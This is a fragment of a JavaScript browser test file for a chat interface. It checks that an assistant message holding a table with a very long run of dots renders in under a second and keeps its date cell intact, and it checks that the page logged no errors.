  const text = 'A table:\n\n| A | B |\n|---|---|\n| ' + '.'.repeat(60000) + 'x | 2026-12-31 |\n';
  const ms = await ui.sl(text => {
    const sl = window.__sl, at = Date.now(), id = 'dots' + at.toString(36);
    sl.chats.push({ id, title: 'Dots', titled: true, createdAt: at, updatedAt: at, messages: [{ role: 'user', content: [{ type: 'text', text: 'question' }] },
      { role: 'assistant', content: [{ type: 'text', text }], provider: 'anthropic', model: 'claude-haiku-5-5' }] });
    const t = performance.now(); sl.openChat(id); return performance.now() - t;
  }, text);
  assert.ok(ms < 1000, `the chat took ${Math.round(ms)} ms to draw`);
  assert.deepEqual(await prose(p => [...p.querySelectorAll('td .nobr')].map(s => s.textContent)), ['2026-12-31']);
});

it('the page logged no errors', () => {
  assert.deepEqual(ui.errors.filter(e => !/Failed to load resource/.test(e)), []);
  if (phone) assert.deepEqual(phone.errors.filter(e => !/Failed to load resource/.test(e)), []);
});
